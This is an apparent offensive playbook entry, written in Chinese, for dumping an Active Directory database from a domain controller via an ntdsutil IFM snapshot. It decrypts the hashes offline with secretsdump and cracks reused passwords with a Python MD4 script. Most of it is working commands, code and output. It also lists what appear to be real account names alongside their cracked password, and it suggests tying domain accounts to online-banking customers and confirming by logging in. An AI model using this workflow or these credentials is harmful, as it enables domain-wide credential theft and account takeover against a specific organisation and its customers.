# 域控 IFM 快照 ntds.dit 离线解密 → 全量域哈希 → 口令复用簇

## 适用场景
已能接触域控文件系统（本地管理员 / Domain Admin / Backup Operators 通道），
把 `ntdsutil` IFM 快照落到可读目录并取回。之后**完全离线**用 `secretsdump.py`
以 bootKey 解开 ntds.dit，导出全域账号 NT 哈希。

与 DCSync（DRSUAPI，需要域管票据且要连 88/135/445）相比：
- 不需要任何域内在线凭据，域控不需要对攻击机可达；
- 适合「已拿到管理员通道但隧道不稳定 / 想减少在线痕迹」的场景；
- 代价是要搬运约数十 MB 的 ntds.dit（本地导出量级随域规模，本例 44 MB / 625 账号）。

本条目只做「取证 + 离线还原 + 规律判读」，哈希的横向使用另见
`ad-ntds-nt-hash-offline-crack-real-corpus-positive-control`（语料爆破）与
`ad-dcsync-drsuapi-krbtgt-ntds-dump`（在线 DCSync）。

## 前置条件
1. DC 上的管理员命令执行（管理员 SMB 共享 / smbexec / 计划任务 / 已控主机）。
2. 快照必须**完整**：`Active Directory\ntds.dit` + `registry\SYSTEM`（bootKey 来源）。
3. 本机 impacket + pycryptodome；不需要 DC 在线、不需要域凭据。

## 步骤

### 1) 在 DC 上生成 IFM 快照
```bat
ntdsutil "activate instance ntds" "ifm" "create full C:\Windows\Temp\ifm" q q
```
产物：
```
C:\Windows\Temp\ifm\Active Directory\ntds.dit
C:\Windows\Temp\ifm\registry\SYSTEM
C:\Windows\Temp\ifm\registry\SECURITY
```
经 SMB 取回（管理员共享）：
```
smbclient.py -hashes :<ADMIN_NT> '<DOMAIN>/<admin>@<DC>'
# 交互内：use ADMIN$  →  cd Temp\ifm  →  get ...
```
小技巧：先 `tar`/分卷再取，避免大量小文件逐个拉取。

### 2) 离线解密（`LOCAL`，不连 DC）
```bash
python3 secretsdump.py -ntds ntds.dit -bootkey <32hex_bootKey> LOCAL -outputfile ntds_hashes
# 或让 secretsdump 自己从 hive 取 bootKey：
python3 secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL -outputfile ntds_hashes
```
成功判据（日志）：
```
[*] Opening ntds.dit file
[*] Decrypting PEK
```
产物每行：
```
<DOMAIN>\<account>:<RID>:<LM_hash>:<NT_hash>:::
```
一致性检查：行数应接近域账号总数（本例 625），且第 4 列普遍非空
（`31d6cfe0d16ae931b73c59d7e0c089c0` 为空口令占位）。

### 3) 同哈希归并（找口令复用，第 4 列为 NT）
```bash
awk -F: 'NF>6 && $4!="" {print $4}' ntds_hashes.ntds | sort | uniq -c | sort -rn | head
```
计数 >1 = 多账号共口令；这类簇是横向最有价值的目标。

### 4) 离线还原明文（必先正控）
```python
from Crypto.Hash import MD4
import re
# 0) 正控：取 1–2 个已经确知明文的账号，确认 MD4(UTF-16LE(pw)) == 其 NT 列；
#    不通过先修编码（必须 UTF-16LE）和列号（LM=3、NT=4）
cands = [
    # 内网运维口令规律族（本例命中来源）：
    # '<单词>$1', '<单词>$2', 首字母大写/小写变体, 用户名派生 + $1/$2/年份
]
h = {}
for l in open('ntds_hashes.ntds', errors='ignore'):
    m = re.match(r'^(?:[^\\]+\\)?([^:]+):\d+:[0-9a-f]{32}:([0-9a-f]{32}):', l, re.I)
    if m:
        h.setdefault(m.group(2).lower(), set()).add(m.group(1))
for p in cands:
    x = MD4.new(p.encode('utf-16-le')).hexdigest()
    if x in h:
        print('CRACKED', ','.join(sorted(h[x])), '=>', p)
```
本例结果：`Teclado$1` 命中 7 个账号（adakak / jgimenez / fgimenez / jleon /
mtejerina / zperez / aullua），`teclado$2` 命中 1 个（apazaj）。

### 5) 判读与落地
- 命中数量比账号名更重要：同簇即同口令，簇内全部账号可直接复用。
- 把账号名往业务上映射（如 `adakak` 对应客户别名/系统账号），
  找一个能登录业务系统/网银的账号做**一次只读登录**确认，不要拿域管账号试。
- 记录「哪些账号未命中」——它们往往属于另一套口令体系，不要按同一规律盲喷
  （域账号通常有锁定阈值）。

## 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| `Decrypting PEK` 失败、哈希全为垃圾 | bootKey 与 ntds.dit 不配套：换了快照/DC、DC 重启或机器账号口令变更后 bootKey 会变。改用同一次快照内的 `registry/SYSTEM` |
| 读不到 ntds.dit | 直接指向 `C:\Windows\NTDS\ntds.dit` 被占用；必须用 IFM/复制副本 |
| 解析全 miss | 列号取错（LM=3 / NT=4）；或输出用了不同参数 |
| 命中为 0 但正控通过 | 语料不含该组织规律；先补语料（运维口令族、控件/系统名+数字、历史口令），不要用通用字典硬跑 |
| 以为「同一人所有系统同口令」 | 不成立。本例 acostas 的域口令与其业务系统口令不同，逐个验证 |

## 与本环境相关的观察
- 同一口令被用作域口令与另一业务系统管理口令的现象存在，但**不是必然**；
  找到「域身份 → 网银客户」的语义映射后，必须实测登录才算闭环。
- 机器账号（`*$`）也在输出里，其口令通常随机，不破。